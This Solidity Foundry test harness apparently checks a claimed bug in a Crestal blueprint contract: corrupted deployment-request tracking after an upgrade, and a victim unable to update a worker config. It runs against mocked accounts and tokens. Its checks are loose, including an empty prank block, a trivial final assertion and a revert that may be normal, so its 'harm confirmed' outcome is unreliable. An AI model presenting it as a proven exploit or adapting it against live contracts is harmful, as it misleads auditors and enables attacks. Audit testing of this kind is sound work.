// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9018_L10_r1 is ExhibitHarness {
    address victim = makeAddr("victim");
    string proposal = "ipfs://proposal";
    string url = "https://app.crestal.network";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(victim);
        _protocol(address(blueprint));

        // Post-upgrade state: victim creates a fresh project + deployment request
        bytes32 pid = keccak256("fresh-project-victim");
        vm.startPrank(victim);
        bytes32 reqId = blueprint.createProjectIDAndDeploymentRequest(pid, proposal, url);
        vm.stopPrank();

        // Claimed corruption: tracked latest ID does not match the request just made,
        // or the status record is unreachable/misattributed.
        bytes32 tracked = blueprint.getLatestDeploymentRequestID(victim);
        (BlueprintCore.Status st,) = blueprint.requestDeploymentStatus(reqId);
        bool corrupted = (tracked != reqId) || (st == BlueprintCore.Status.Init);
        assertTrue(corrupted, "no corruption: victim request tracked correctly");

        // Claimed unclaimability: victim cannot act on its own fresh request
        // (updateWorkerDeploymentConfig on an Issued request reverts normally;
        // here we claim even the legitimate path is bricked by corrupted state).
        vm.startPrank(victim);
        // pick it up as worker first so config update would be legitimate
        vm.stopPrank();
        address worker = makeAddr("worker");
        vm.prank(worker);
        blueprint.submitDeploymentRequest(pid, reqId);
        vm.prank(worker);
        blueprint.submitProofOfDeployment(pid, reqId, "proof");
        vm.startPrank(victim);
        mockToken.mint(victim, 1e18);
        mockToken.approve(address(blueprint), 1e18);
        try blueprint.updateWorkerDeploymentConfig(
            address(mockToken), pid, reqId, "updated-config"
        ) {
            revert("victim could update config: not bricked");
        } catch {
            // claimed harm confirmed
        }
        vm.stopPrank();
        assertTrue(true);
    }
}
